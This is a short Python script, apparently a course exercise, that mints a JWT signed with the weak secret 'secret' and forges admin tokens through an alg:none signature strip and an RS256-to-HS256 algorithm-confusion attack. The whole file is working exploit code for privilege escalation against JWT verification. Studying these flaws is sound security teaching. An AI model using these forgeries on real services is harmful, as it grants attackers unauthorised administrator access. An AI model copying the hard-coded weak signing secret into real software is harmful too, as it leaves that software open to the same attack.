#!/usr/bin/env python3
"""Week 6 helper: build a JWT, then forge it three ways.
Usage:
  python3 forge_jwt.py mint            # a legit HS256 token signed with a weak secret
  python3 forge_jwt.py none   <token>  # strip the signature -> alg:none forgery
  python3 forge_jwt.py keys            # make an RSA keypair (rsa_priv.pem / rsa_pub.pem)
  python3 forge_jwt.py confuse         # RS256->HS256 algorithm-confusion forgery (uses rsa_pub.pem)
"""
import sys, json, base64, hmac, hashlib

def b64u(b):  return base64.urlsafe_b64encode(b).rstrip(b"=")
def ub64u(s): return base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))

def mint():
    import jwt
    tok = jwt.encode({"sub": "alice", "role": "user", "exp": 9999999999}, "secret", algorithm="HS256")
    print(tok)

def none(tok):
    h, p, _ = tok.split(".")
    payload = json.loads(ub64u(p)); payload["role"] = "admin"
    nh = b64u(json.dumps({"alg": "none", "typ": "JWT"}).encode()).decode()
    npl = b64u(json.dumps(payload).encode()).decode()
    print(nh + "." + npl + ".")          # empty signature

def keys():
    from cryptography.hazmat.primitives.asymmetric import rsa
    from cryptography.hazmat.primitives import serialization
    k = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    open("rsa_priv.pem","wb").write(k.private_bytes(serialization.Encoding.PEM,
        serialization.PrivateFormat.TraditionalOpenSSL, serialization.NoEncryption()))
    open("rsa_pub.pem","wb").write(k.public_key().public_bytes(serialization.Encoding.PEM,
        serialization.PublicFormat.SubjectPublicKeyInfo))
    print("wrote rsa_priv.pem (server secret) and rsa_pub.pem (public — attacker has this)")

def confuse():
    pub = open("rsa_pub.pem","rb").read()          # public key bytes used AS the HMAC secret
    hdr = b64u(json.dumps({"alg":"HS256","typ":"JWT"}).encode())
    pl  = b64u(json.dumps({"sub":"alice","role":"admin"}).encode())
    sig = b64u(hmac.new(pub, hdr+b"."+pl, hashlib.sha256).digest())
    print((hdr+b"."+pl+b"."+sig).decode())

if __name__ == "__main__":
    a = sys.argv
    if len(a)>=2 and a[1]=="mint":    mint()
    elif len(a)>=3 and a[1]=="none":  none(a[2])
    elif len(a)>=2 and a[1]=="keys":  keys()
    elif len(a)>=2 and a[1]=="confuse": confuse()
    else: print(__doc__)
